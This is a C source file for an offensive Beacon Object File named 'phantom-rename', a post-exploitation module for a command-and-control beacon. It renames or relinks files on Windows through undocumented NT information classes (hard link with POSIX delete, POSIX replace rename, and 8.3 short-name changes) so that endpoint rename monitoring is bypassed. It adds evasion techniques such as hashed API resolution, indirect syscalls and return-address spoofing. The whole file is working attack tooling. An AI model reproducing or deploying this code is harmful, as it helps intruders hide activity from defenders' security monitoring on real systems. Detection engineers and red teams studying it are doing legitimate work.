/*
 * phantom-rename -- Stealth file rename via undocumented information classes.
 *
 * Three modes that bypass standard rename monitoring:
 *
 *   Mode 0 (link_delete): Hard link + POSIX disposition.
 *     NtOpenFile -> NtSetInformationFile(FileLinkInformationEx, class 72,
 *     flags 0x3) -> NtSetInformationFile(FileDispositionInformationEx,
 *     class 64, flags 0x3) -> NtClose.
 *     Source name vanishes immediately (POSIX semantics).  Destination
 *     name points to source data.  No FileRenameInformation (class 10/65)
 *     IRP ever generated.
 *
 *   Mode 1 (posix_replace): POSIX rename with orphan semantics.
 *     NtOpenFile -> NtSetInformationFile(FileRenameInformationEx, class 65,
 *     flags 0x3) -> NtClose.
 *     Replaced target handles orphaned to $Extend\$Deleted namespace,
 *     disconnected from visible directory.
 *
 *   Mode 2 (short_name): 8.3 short name manipulation.
 *     NtOpenFile -> NtSetInformationFile(FileShortNameInformation,
 *     class 40) -> NtClose.
 *     Arbitrary 8.3 name set.  Bypasses IopOpenLinkOrRenameTarget
 *     dispatch entirely.  Filter Manager name cache NOT invalidated.
 *
 * Args:
 *   1. short:    mode (0, 1, or 2)
 *   2. z-string: source file path (DOS)
 *   3. z-string: destination path (DOS, modes 0/1) or 8.3 name (mode 2)
 *
 * x64 only.
 */

#include <windows.h>

#ifdef TEST
#  undef DECLSPEC_IMPORT
#  define DECLSPEC_IMPORT
#endif

#include "beacon.h"

#ifndef _NTSTATUS_DEFINED
typedef LONG NTSTATUS;
#define _NTSTATUS_DEFINED
#endif

/* =====================================================================
 * NT structures (avoid winternl.h dependency)
 * ===================================================================== */

typedef struct {
    USHORT Length;
    USHORT MaximumLength;
    PWSTR  Buffer;
} BOF_USTR;

typedef struct {
    ULONG     Length;
    HANDLE    RootDirectory;
    BOF_USTR *ObjectName;
    ULONG     Attributes;
    PVOID     SecurityDescriptor;
    PVOID     SecurityQualityOfService;
} BOF_OA;

typedef struct {
    union {
        NTSTATUS  Status;
        PVOID     Pointer;
    };
    ULONG_PTR Information;
} BOF_IOSB;

/*
 * FileLinkInformationEx (class 72) and FileRenameInformationEx (class 65)
 * share the same struct layout.  The kernel interprets the first ULONG as
 * Flags when the Ex class is used.
 */
typedef struct {
    ULONG  Flags;
    HANDLE RootDirectory;
    ULONG  FileNameLength;
    WCHAR  FileName[1];
} BOF_LINK_RENAME_INFO;

/* FileDispositionInformationEx (class 64). */
typedef struct {
    ULONG Flags;
} BOF_DISP_EX_INFO;

/* FileShortNameInformation (class 40) -- FILE_NAME_INFORMATION layout. */
typedef struct {
    ULONG FileNameLength;
    WCHAR FileName[1];
} BOF_SHORT_NAME_INFO;

/* =====================================================================
 * Constants
 * ===================================================================== */

#define BOF_OBJ_CI              0x00000040u

/* Access masks */
#define BOF_DELETE              0x00010000u
#define BOF_FILE_WRITE_ATTR    0x00000100u
#define BOF_SYNCHRONIZE        0x00100000u

/* Share access (all three: read | write | delete) */
#define BOF_SHARE_RWD          0x00000007u

/* Open options */
#define BOF_FILE_SYNC_NONALERT 0x00000020u
#define BOF_FILE_BACKUP_INTENT 0x00004000u

/* Information classes */
#define BOF_CLS_SHORT_NAME     40u
#define BOF_CLS_DISP_EX       64u
#define BOF_CLS_RENAME_EX     65u
#define BOF_CLS_LINK_EX       72u

/* Flags (identical constants for link/rename/disposition Ex) */
#define BOF_FLAG_REPLACE       0x00000001u
#define BOF_FLAG_POSIX         0x00000002u

/* Field offset helper */
#define BOF_FOFF(t, f) ((ULONG)(ULONG_PTR)&(((t *)0)->f))

/* =====================================================================
 * Infrastructure headers (order matters: resolve -> spoof -> syscall)
 * ===================================================================== */

#include "resolve.h"
#include "spoof.h"
#include "syscall.h"

/* =====================================================================
 * Additional DJB2 hash constants (APIs not in resolve.h)
 * ===================================================================== */

#define H_NtOpenFile             0xc29c5019u
#define H_NtSetInformationFile   0x6e88b479u

/* =====================================================================
 * cli4bofs EAX zeroing -- volatile prevents dead-store elimination.
 * ===================================================================== */

static volatile int g_init = 1;

/* =====================================================================
 * Helpers (no CRT dependency)
 * ===================================================================== */

/* Byte-by-byte zero fill -- prevents compiler from emitting memset. */
static void bof_zero(volatile BYTE *dst, SIZE_T n)
{
    SIZE_T i;
    for (i = 0; i < n; i++) dst[i] = 0;
}

/* Byte-by-byte copy -- prevents compiler from emitting memcpy. */
static void bof_cpy(volatile BYTE *dst, const BYTE *src, SIZE_T n)
{
    SIZE_T i;
    for (i = 0; i < n; i++) dst[i] = src[i];
}

/*
 * Build NT object path (\??\<dos_path>) from operator-supplied DOS path.
 * Returns wchar count (excluding null terminator), or 0 on failure.
 * Optionally fills a BOF_USTR if us is non-NULL.
 */
static int build_nt_path(const char *dos, int dosLen,
                         wchar_t *buf, int bufMax,
                         BOF_USTR *us)
{
    int i, pos = 0;
    if (bufMax < 6) return 0;
    buf[pos++] = L'\\';
    buf[pos++] = L'?';
    buf[pos++] = L'?';
    buf[pos++] = L'\\';
    for (i = 0; i < dosLen && dos[i] && pos < bufMax - 1; i++)
        buf[pos++] = (wchar_t)(unsigned char)dos[i];
    buf[pos] = L'\0';
    if (us) {
        us->Length        = (USHORT)(pos * sizeof(wchar_t));
        us->MaximumLength = us->Length + sizeof(wchar_t);
        us->Buffer        = buf;
    }
    return pos;
}

/*
 * Convert narrow string to wide (no NT prefix).  For 8.3 short names.
 * Returns wchar count (excluding null terminator).
 */
static int to_wide(const char *src, int srcLen,
                   wchar_t *buf, int bufMax)
{
    int i, pos = 0;
    for (i = 0; i < srcLen && src[i] && pos < bufMax - 1; i++)
        buf[pos++] = (wchar_t)(unsigned char)src[i];
    buf[pos] = L'\0';
    return pos;
}

/* =====================================================================
 * go() -- BOF entry point
 * ===================================================================== */

void go(char *args, int len)
{
#ifndef _WIN64
    (void)args; (void)len;
    BeaconPrintf(CALLBACK_ERROR, "x64 only");
    g_init = 0;
    return;
#else
    /* ---- Local variables -------------------------------------------- */
    datap       parser;
    short       mode;
    char       *srcPath  = NULL;
    int         srcLen   = 0;
    char       *dstPath  = NULL;
    int         dstLen   = 0;

    PVOID       ntdll    = NULL;
    SC_ENTRY    sc_of;    /* NtOpenFile            */
    SC_ENTRY    sc_si;    /* NtSetInformationFile  */
    SC_ENTRY    sc_cl;    /* NtClose               */

    HANDLE      hFile    = NULL;
    NTSTATUS    st;

    wchar_t     srcNt[520];
    wchar_t     dstWide[520];
    BOF_USTR    srcUs;
    BOF_OA      oa;
    BOF_IOSB    iosb;

    /* ---- Parse operator arguments ---------------------------------- */
    BeaconDataParse(&parser, args, len);
    mode    = BeaconDataShort(&parser);
    srcPath = BeaconDataExtract(&parser, &srcLen);
    dstPath = BeaconDataExtract(&parser, &dstLen);

    if (!srcPath || srcLen <= 1 || !dstPath || dstLen <= 1) {
        BeaconPrintf(CALLBACK_ERROR, "args");
        g_init = 0; return;
    }
    if (mode < 0 || mode > 2) {
        BeaconPrintf(CALLBACK_ERROR, "mode");
        g_init = 0; return;
    }

    /* ---- Module resolution (PEB walk, zero strings) ---------------- */
    ntdll = resolve_module(H_NTDLL_DLL);
    if (!ntdll) {
        BeaconPrintf(CALLBACK_ERROR, "mod");
        g_init = 0; return;
    }

    /* ---- NT API resolution (SSN + function address) ---------------- */
    if (!sc_resolve(ntdll, H_NtOpenFile,           &sc_of) ||
        !sc_resolve(ntdll, H_NtSetInformationFile, &sc_si) ||
        !sc_resolve(ntdll, H_NtClose,              &sc_cl)) {
        BeaconPrintf(CALLBACK_ERROR, "res");
        g_init = 0; return;
    }

    /* ---- Indirect syscall gadget + return-address spoof ------------ */
    if (!sc_init_gadget(ntdll)) {
        BeaconPrintf(CALLBACK_ERROR, "gad");
        g_init = 0; return;
    }
    init_spoof(sc_cl.fn_addr);

    /* ---- Build source NT path (\??\<dos_path>) --------------------- */
    if (!build_nt_path(srcPath, srcLen, srcNt, 520, &srcUs)) {
        BeaconPrintf(CALLBACK_ERROR, "src");
        g_init = 0; return;
    }

    bof_zero((volatile BYTE *)&oa, sizeof(oa));
    oa.Length     = sizeof(oa);
    oa.ObjectName = &srcUs;
    oa.Attributes = BOF_OBJ_CI;

    /* ================================================================
     * MODE 0: link_delete
     *
     * Chain: NtOpenFile(DELETE|FILE_WRITE_ATTRIBUTES|SYNCHRONIZE)
     *   -> NtSetInformationFile(FileLinkInformationEx, class 72, flags 0x3)
     *   -> NtSetInformationFile(FileDispositionInformationEx, class 64, 0x3)
     *   -> NtClose
     *
     * IRP profile:
     *   IRP_MJ_SET_INFORMATION with FileInformationClass=72 (link)
     *   IRP_MJ_SET_INFORMATION with FileInformationClass=64 (disposition)
     *   IRP_MJ_CLEANUP + IRP_MJ_CLOSE on original handle
     *   NO FileRenameInformation (10/65) IRP at any point
     * ================================================================ */
    if (mode == 0) {
        ULONG access = BOF_DELETE | BOF_FILE_WRITE_ATTR | BOF_SYNCHRONIZE;
        ULONG opts   = BOF_FILE_SYNC_NONALERT;
        int   dstWc;
        __attribute__((aligned(8))) BYTE infoBuf[1024];
        BOF_LINK_RENAME_INFO *li;
        ULONG liLen;
        BOF_DISP_EX_INFO disp;

        /* Open source file */
        bof_zero((volatile BYTE *)&iosb, sizeof(iosb));
        st = ISYSCALL6(&sc_of,
            &hFile, access, &oa, &iosb, BOF_SHARE_RWD, opts);
        if (st != 0) {
            BeaconPrintf(CALLBACK_ERROR, "e1: 0x%08lx", (unsigned long)st);
            g_init = 0; return;
        }

        /* Build destination NT path */
        dstWc = build_nt_path(dstPath, dstLen, dstWide, 520, NULL);
        if (dstWc <= 0) {
            BeaconPrintf(CALLBACK_ERROR, "dst");
            goto cleanup;
        }

        /* Step 1: FileLinkInformationEx (class 72) -- create hard link
         * at destination with POSIX semantics. */
        bof_zero((volatile BYTE *)infoBuf, sizeof(infoBuf));
        li = (BOF_LINK_RENAME_INFO *)infoBuf;
        li->Flags          = BOF_FLAG_REPLACE | BOF_FLAG_POSIX;
        li->RootDirectory  = NULL;
        li->FileNameLength = (ULONG)(dstWc * sizeof(WCHAR));
        bof_cpy((volatile BYTE *)li->FileName,
                (const BYTE *)dstWide,
                li->FileNameLength);
        liLen = BOF_FOFF(BOF_LINK_RENAME_INFO, FileName) + li->FileNameLength;

        bof_zero((volatile BYTE *)&iosb, sizeof(iosb));
        st = ISYSCALL5(&sc_si,
            hFile, &iosb, li, liLen, BOF_CLS_LINK_EX);
        if (st != 0) {
            BeaconPrintf(CALLBACK_ERROR, "e2: 0x%08lx", (unsigned long)st);
            goto cleanup;
        }

        /* Step 2: FileDispositionInformationEx (class 64) -- delete
         * source name with POSIX semantics (immediate on NtClose). */
        bof_zero((volatile BYTE *)&disp, sizeof(disp));
        disp.Flags = BOF_FLAG_REPLACE | BOF_FLAG_POSIX;

        bof_zero((volatile BYTE *)&iosb, sizeof(iosb));
        st = ISYSCALL5(&sc_si,
            hFile, &iosb, &disp, (ULONG)sizeof(disp), BOF_CLS_DISP_EX);
        if (st != 0) {
            BeaconPrintf(CALLBACK_ERROR, "e3: 0x%08lx", (unsigned long)st);
            goto cleanup;
        }

        /* Close -- source name vanishes immediately (POSIX). */
        ISYSCALL1(&sc_cl, hFile); hFile = NULL;
        BeaconPrintf(CALLBACK_OUTPUT, "L ok");
        g_init = 0;
        return;
    }

    /* ================================================================
     * MODE 1: posix_replace
     *
     * Chain: NtOpenFile(DELETE|SYNCHRONIZE)
     *   -> NtSetInformationFile(FileRenameInformationEx, class 65, 0x3)
     *   -> NtClose
     *
     * IRP profile:
     *   IRP_MJ_SET_INFORMATION with FileInformationClass=65
     *   Replaced target handles orphaned to $Extend\$Deleted
     * ================================================================ */
    if (mode == 1) {
        ULONG access = BOF_DELETE | BOF_SYNCHRONIZE;
        ULONG opts   = BOF_FILE_SYNC_NONALERT;
        int   dstWc;
        __attribute__((aligned(8))) BYTE infoBuf[1024];
        BOF_LINK_RENAME_INFO *ri;
        ULONG riLen;

        /* Open source file */
        bof_zero((volatile BYTE *)&iosb, sizeof(iosb));
        st = ISYSCALL6(&sc_of,
            &hFile, access, &oa, &iosb, BOF_SHARE_RWD, opts);
        if (st != 0) {
            BeaconPrintf(CALLBACK_ERROR, "e1: 0x%08lx", (unsigned long)st);
            g_init = 0; return;
        }

        /* Build destination NT path */
        dstWc = build_nt_path(dstPath, dstLen, dstWide, 520, NULL);
        if (dstWc <= 0) {
            BeaconPrintf(CALLBACK_ERROR, "dst");
            goto cleanup;
        }

        /* FileRenameInformationEx (class 65) -- POSIX rename. */
        bof_zero((volatile BYTE *)infoBuf, sizeof(infoBuf));
        ri = (BOF_LINK_RENAME_INFO *)infoBuf;
        ri->Flags          = BOF_FLAG_REPLACE | BOF_FLAG_POSIX;
        ri->RootDirectory  = NULL;
        ri->FileNameLength = (ULONG)(dstWc * sizeof(WCHAR));
        bof_cpy((volatile BYTE *)ri->FileName,
                (const BYTE *)dstWide,
                ri->FileNameLength);
        riLen = BOF_FOFF(BOF_LINK_RENAME_INFO, FileName) + ri->FileNameLength;

        bof_zero((volatile BYTE *)&iosb, sizeof(iosb));
        st = ISYSCALL5(&sc_si,
            hFile, &iosb, ri, riLen, BOF_CLS_RENAME_EX);
        if (st != 0) {
            BeaconPrintf(CALLBACK_ERROR, "e2: 0x%08lx", (unsigned long)st);
            goto cleanup;
        }

        ISYSCALL1(&sc_cl, hFile); hFile = NULL;
        BeaconPrintf(CALLBACK_OUTPUT, "R ok");
        g_init = 0;
        return;
    }

    /* ================================================================
     * MODE 2: short_name
     *
     * Chain: NtOpenFile(DELETE|FILE_WRITE_ATTRIBUTES|SYNCHRONIZE,
     *                   FILE_SYNCHRONOUS_IO_NONALERT|FILE_OPEN_FOR_BACKUP_INTENT)
     *   -> NtSetInformationFile(FileShortNameInformation, class 40)
     *   -> NtClose
     *
     * IRP profile:
     *   IRP_MJ_SET_INFORMATION with FileInformationClass=40
     *   Bypasses IopOpenLinkOrRenameTarget dispatch
     *   Filter Manager name cache NOT invalidated
     *   NO FileRenameInformation (10/65) IRP
     * ================================================================ */
    {
        ULONG access = BOF_DELETE | BOF_FILE_WRITE_ATTR | BOF_SYNCHRONIZE;
        ULONG opts   = BOF_FILE_SYNC_NONALERT | BOF_FILE_BACKUP_INTENT;
        int   nameWc;
        __attribute__((aligned(8))) BYTE infoBuf[256];
        BOF_SHORT_NAME_INFO *sni;
        ULONG sniLen;

        /* Open source file */
        bof_zero((volatile BYTE *)&iosb, sizeof(iosb));
        st = ISYSCALL6(&sc_of,
            &hFile, access, &oa, &iosb, BOF_SHARE_RWD, opts);
        if (st != 0) {
            BeaconPrintf(CALLBACK_ERROR, "e1: 0x%08lx", (unsigned long)st);
            g_init = 0; return;
        }

        /* Convert 8.3 name to wide (no NT prefix) */
        nameWc = to_wide(dstPath, dstLen, dstWide, 520);
        if (nameWc <= 0) {
            BeaconPrintf(CALLBACK_ERROR, "name");
            goto cleanup;
        }

        /* FileShortNameInformation (class 40) */
        bof_zero((volatile BYTE *)infoBuf, sizeof(infoBuf));
        sni = (BOF_SHORT_NAME_INFO *)infoBuf;
        sni->FileNameLength = (ULONG)(nameWc * sizeof(WCHAR));
        bof_cpy((volatile BYTE *)sni->FileName,
                (const BYTE *)dstWide,
                sni->FileNameLength);
        sniLen = BOF_FOFF(BOF_SHORT_NAME_INFO, FileName) + sni->FileNameLength;

        bof_zero((volatile BYTE *)&iosb, sizeof(iosb));
        st = ISYSCALL5(&sc_si,
            hFile, &iosb, sni, sniLen, BOF_CLS_SHORT_NAME);
        if (st != 0) {
            BeaconPrintf(CALLBACK_ERROR, "e2: 0x%08lx", (unsigned long)st);
            goto cleanup;
        }

        ISYSCALL1(&sc_cl, hFile); hFile = NULL;
        BeaconPrintf(CALLBACK_OUTPUT, "S ok");
        g_init = 0;
        return;
    }

    /* ---- Shared error cleanup -------------------------------------- */
cleanup:
    if (hFile) ISYSCALL1(&sc_cl, hFile);
    g_init = 0;

#endif /* _WIN64 */
}
